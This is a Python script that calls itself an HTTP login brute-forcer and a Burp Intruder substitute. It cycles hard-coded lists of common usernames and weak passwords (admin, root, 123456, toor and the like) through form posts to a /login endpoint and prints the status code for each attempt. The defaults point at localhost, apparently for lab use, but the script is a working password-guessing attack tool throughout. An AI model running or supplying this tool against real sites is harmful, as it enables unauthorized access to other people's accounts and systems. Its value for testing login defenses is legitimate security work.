"""HTTP login brute-forcer — works on Kali or Windows (Burp-Intruder substitute)."""
import argparse
import itertools
import time

import urllib.request
import urllib.error

USERS = ["admin", "root", "administrator", "user", "test", "operator",
         "backup", "webmaster", "sysadmin", "manager"]
PASSES = ["123456", "password", "admin", "12345678", "qwerty", "letmein",
          "welcome", "admin123", "P@ssw0rd", "root", "toor", "12345"]


def try_login(host, port, user, pw, timeout=3):
    body = f"username={user}&password={pw}".encode()
    req = urllib.request.Request(
        f"http://{host}:{port}/login", data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": "BurpSuite"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            r.read()
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except OSError:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--rounds", type=int, default=200)
    ap.add_argument("--delay", type=float, default=0.05)
    a = ap.parse_args()
    n = 0
    for user, pw in itertools.cycle(itertools.product(USERS, PASSES)):
        if n >= a.rounds:
            break
        st = try_login(a.host, a.port, user, pw)
        print(f"  {user:14} : {pw:12} -> {st}")
        n += 1
        time.sleep(a.delay)
    print(f"done — {n} attempts")


if __name__ == "__main__":
    main()
